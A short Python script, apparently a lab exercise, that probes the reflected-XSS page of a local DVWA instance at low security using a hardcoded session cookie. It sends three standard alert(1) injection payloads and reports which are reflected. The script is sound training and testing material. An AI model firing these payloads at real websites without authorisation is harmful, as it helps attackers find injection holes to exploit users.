import requests

# ✅ COOKIES HERE
cookies = {
    "PHPSESSID":"llkkbinpl49hm5m1vl197kng06",        
    "security": "low"
}

target = "http://localhost/dvwa/vulnerabilities/xss_r/?name="

xss_payloads = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "'\"><script>alert(1)</script>"
]

print("[*] Testing XSS on DVWA...")
print("-" * 40)

for payload in xss_payloads:
    url = target + payload
    
    # ✅ cookies=cookies IN REQUEST
    response = requests.get(url, cookies=cookies)
    
    if payload in response.text:
        print(f"[VULNERABLE!] XSS found: {payload}")
    else:
        print(f"[Safe] {payload}")